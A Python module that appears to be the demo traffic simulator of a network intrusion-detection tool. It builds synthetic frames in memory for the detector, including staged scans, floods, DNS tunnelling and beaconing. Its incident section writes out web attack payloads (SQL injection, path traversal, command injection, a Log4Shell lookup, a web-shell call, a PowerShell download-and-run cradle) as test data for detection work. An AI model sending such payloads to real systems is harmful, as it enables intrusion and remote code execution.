"""Demo traffic. Builds real frames in memory and feeds them through the normal parse/detect
path. Nothing is ever transmitted on a network. Staged incidents repeat every cycle."""
import asyncio, heapq, itertools, random, time
from . import base
from .. import frames as F

INT = ["10.0.0.5", "10.0.0.9", "10.0.0.12", "10.0.0.14", "10.0.0.23", "10.0.0.31", "10.0.0.41", "10.0.0.52", "10.0.0.77", "10.0.0.80"]
EXT = ["142.250.77.14", "151.101.1.69", "52.95.110.1", "13.107.42.14", "17.253.144.10", "104.16.132.229", "34.117.65.55"]
NAMES = ["www.example.com", "mail.example.com", "api.github.com", "cdn.jsdelivr.net", "update.microsoft.com", "fonts.gstatic.com", "login.example.org"]
CYCLE = 120.0
ALPHA = "abcdefghijklmnopqrstuvwxyz234567"


class Simulator(base.Source):
    kind = "demo"
    label = "Demo simulator"

    def __init__(self, speed: float = 1.0, seed: int | None = None):
        self.speed, self.r = speed, random.Random(seed)
        self.heap, self.seq, self.sent, self.cycle = [], itertools.count(), 0, 0

    def at(self, t: float, buf: bytes):
        heapq.heappush(self.heap, (t, next(self.seq), buf))

    # ----- background traffic ------------------------------------------------
    def session(self, t: float):
        r = self.r
        kind = r.choices(["https", "dns", "http", "ping", "arp", "smb"], [38, 28, 14, 6, 6, 8])[0]
        a = r.choice(INT)
        sp = r.randrange(32768, 61000)
        if kind == "https":
            b = r.choice(EXT); n = r.randrange(3, 9)
            self.at(t, F.tcp(a, b, sp, 443, "S")); self.at(t + .02, F.tcp(b, a, 443, sp, "SA"))
            self.at(t + .021, F.tcp(a, b, sp, 443, "A")); self.at(t + .03, F.tcp(a, b, sp, 443, "PA", F.tls_client_hello(r.choice(NAMES))))
            for i in range(n):
                self.at(t + .06 + i * .01, F.tcp(b, a, 443, sp, "PA", b"\x17\x03\x03" + bytes(r.randrange(200, 1300))))
            self.at(t + .3, F.tcp(a, b, sp, 443, "FA"))
        elif kind == "dns":
            n = r.choice(NAMES)
            self.at(t, F.dns_query(a, "10.0.0.1", n, sport=sp)); self.at(t + .01, F.dns_response("10.0.0.1", a, n, dport=sp))
        elif kind == "http":
            self.at(t, F.tcp(a, "10.0.0.80", sp, 80, "S")); self.at(t + .01, F.tcp("10.0.0.80", a, 80, sp, "SA"))
            self.at(t + .02, F.tcp(a, "10.0.0.80", sp, 80, "PA", F.http_get(r.choice(["/", "/products?page=2", "/about", "/cart"]))))
            self.at(t + .05, F.tcp("10.0.0.80", a, 80, sp, "PA", b"HTTP/1.1 200 OK\r\n\r\n" + bytes(900)))
        elif kind == "ping":
            self.at(t, F.icmp(a, "10.0.0.1", 8)); self.at(t + .005, F.icmp("10.0.0.1", a, 0))
        elif kind == "arp":
            self.at(t, F.arp(1, a, "10.0.0.1"))
            self.at(t + .001, F.arp(2, "10.0.0.1", a))
        else:
            b = r.choice([h for h in ("10.0.0.31", "10.0.0.12") if h != a])
            self.at(t, F.tcp(a, b, sp, 445, "S")); self.at(t + .01, F.tcp(b, a, 445, sp, "SA"))
            for i in range(4):
                self.at(t + .03 + i * .01, F.tcp(a, b, sp, 445, "PA", bytes(r.randrange(100, 1400))))

    # ----- staged incidents ---------------------------------------------------
    def plan_cycle(self, c0: float):
        r, S = self.r, self.speed
        T = lambda x: c0 + x / S
        for i in range(220):                                              # port scan
            self.at(T(6) + i * .02 / S, F.tcp("185.220.101.4", "10.0.0.12", 44211, 1 + i * 3 % 1024 + i, "S"))
        for i in range(32):                                               # SSH brute force
            sp = 39000 + i
            self.at(T(14) + i * .4 / S, F.tcp("45.155.205.9", "10.0.0.5", sp, 22, "S"))
            self.at(T(14) + i * .4 / S + .01, F.tcp("10.0.0.5", "45.155.205.9", 22, sp, "SA"))
            self.at(T(14) + i * .4 / S + .05, F.tcp("45.155.205.9", "10.0.0.5", sp, 22, "R"))
        web = ["/item.php?id=1' UNION SELECT NULL,NULL--", "/download?file=../../../etc/passwd", "/search?q=<script>alert(1)</script>",
               "/ping?host=1;cat /etc/passwd", "/?x=${jndi:ldap://x.example/a}", "/uploads/c99.php?cmd=id", "/item.php?id=1 OR 1=1"]
        for i, u in enumerate(web):
            self.at(T(22) + i * .6 / S, F.tcp("198.51.100.23", "10.0.0.80", 50000 + i, 80, "PA", F.http_get(u, ua="sqlmap/1.7.2")))
        for i in range(28):                                               # DNS tunnelling
            lab = "".join(r.choice(ALPHA) for _ in range(30))
            self.at(T(30) + i * .5 / S, F.dns_query("10.0.0.41", "8.8.4.4", f"{lab}.t.badcdn.top", 16))
        for i in range(36):                                               # beaconing
            t = T(38) + i * 3.0 / S + r.uniform(-.1, .1) / S
            self.at(t, F.tcp("10.0.0.77", "103.41.167.2", 41000 + i, 443, "S"))
            self.at(t + .05, F.tcp("10.0.0.77", "103.41.167.2", 41000 + i, 443, "PA", F.tls_client_hello("cdn-update.example")))
        bulk = F.tcp("10.0.0.23", "91.214.124.7", 51234, 443, "PA", b"\x17\x03\x03" + bytes(1400))
        for i in range(16500):                                            # exfiltration
            self.at(T(45) + i * 0.0033 / S, bulk)
        self.at(T(60), F.tcp("10.0.0.52", "10.0.0.31", 40001, 21, "PA", b"USER backup\r\n"))
        self.at(T(60.1), F.tcp("10.0.0.52", "10.0.0.31", 40001, 21, "PA", b"PASS hunter2\r\n"))
        self.at(T(61), F.tcp("10.0.0.14", "10.0.0.80", 40002, 80, "PA", F.http_get("/admin", extra="Authorization: Basic YWRtaW46c2VjcmV0\r\n")))
        self.at(T(62), F.arp(2, "10.0.0.1", "10.0.0.9"))
        self.at(T(63), F.arp(2, "10.0.0.1", "10.0.0.9", smac=bytes.fromhex("02deadbeef01")))
        self.at(T(70), F.tcp("10.0.0.9", "52.95.110.1", 40010, 443, "PA", F.tls_client_hello("legacy.example.net", 0x0301)))
        self.at(T(75), F.dns_query("10.0.0.14", "10.0.0.1", "c2.evil-feed.example"))
        for i in range(1400):                                             # SYN flood from spoofed sources
            self.at(T(85) + i * .002 / S, F.tcp(f"203.0.113.{i % 200 + 1}", "10.0.0.80", 1024 + i, 80, "S"))
        # layer-2/3 and fingerprint incidents
        mac_of = lambda i: bytes([2, 0, self.cycle % 256, 0, i // 256, i % 256])
        self.at(T(49), F.dhcp(2, bytes.fromhex("02aabbccddee"), "10.0.0.1"))
        self.at(T(52), F.dhcp(2, bytes.fromhex("02aabbccddee"), "10.0.0.250"))                       # second DHCP server answers
        for i in range(25):                                                                          # NXDOMAIN spike
            self.at(T(66) + i * .2 / S, F.dns_response("10.0.0.1", "10.0.0.14", f"x{i}{self.cycle}.nodomain.test", dport=5353, rcode=3))
        self.at(T(68), F.vlan_double("10.0.0.9", "10.0.0.1"))                                         # double-tagged frame
        self.at(T(72), F.ip_fragment("185.220.101.4", "10.0.0.80", 900 + self.cycle, 0, 32))         # overlapping fragments
        self.at(T(72.1), F.ip_fragment("185.220.101.4", "10.0.0.80", 900 + self.cycle, 24, 32, mf=False))
        self.at(T(78), F.tcp("10.0.0.14", "52.95.110.1", 40030, 443, "PA", F.tls_client_hello("beacon.example", 0x0303, ciphers=(0x1301, 0xC02B), groups=(29, 23), formats=(0,))))
        for i in range(40):                                                                          # DHCP starvation
            self.at(T(92) + i * .05 / S, F.dhcp(1, mac_of(i)))
        for i in range(260):                                                                         # MAC flooding
            self.at(T(96) + i * .006 / S, F.raw_eth(mac_of(1000 + i), b"\x04" * 6, "10.0.0.9", "10.0.0.1"))
        if self.cycle >= 1:                                                                          # new admin relationship after the learning period
            self.at(T(104), F.tcp("10.0.0.9", "10.0.0.12", 40040, 3389, "S"))
        self.at(T(100), F.tcp("10.0.0.23", "10.0.0.31", 40020, 8080, "PA",
                              b"POST /x HTTP/1.1\r\n\r\npowershell -c (New-Object Net.WebClient).DownloadString('http://x/a.ps1')"))

    async def run(self, hub):
        t = time.time()
        c0, rate_acc = t, 0.0
        self.plan_cycle(c0)
        while True:
            await asyncio.sleep(0.05)
            now = time.time()
            rate_acc += 0.05 * 20 * self.speed
            while rate_acc >= 1:
                self.session(now); rate_acc -= 1
            if now - c0 > CYCLE / self.speed:
                c0 = now; self.cycle += 1; self.plan_cycle(c0)
            n = 0
            while self.heap and self.heap[0][0] <= now:
                ts, _, buf = heapq.heappop(self.heap)
                hub.ingest_frame(ts, buf); self.sent += 1; n += 1
                if n >= 1500:                                  # never starve the web layer
                    await asyncio.sleep(0); n = 0

    def status(self):
        return {"kind": self.kind, "label": self.label, "packets": self.sent, "cycle": self.cycle, "queued": len(self.heap)}
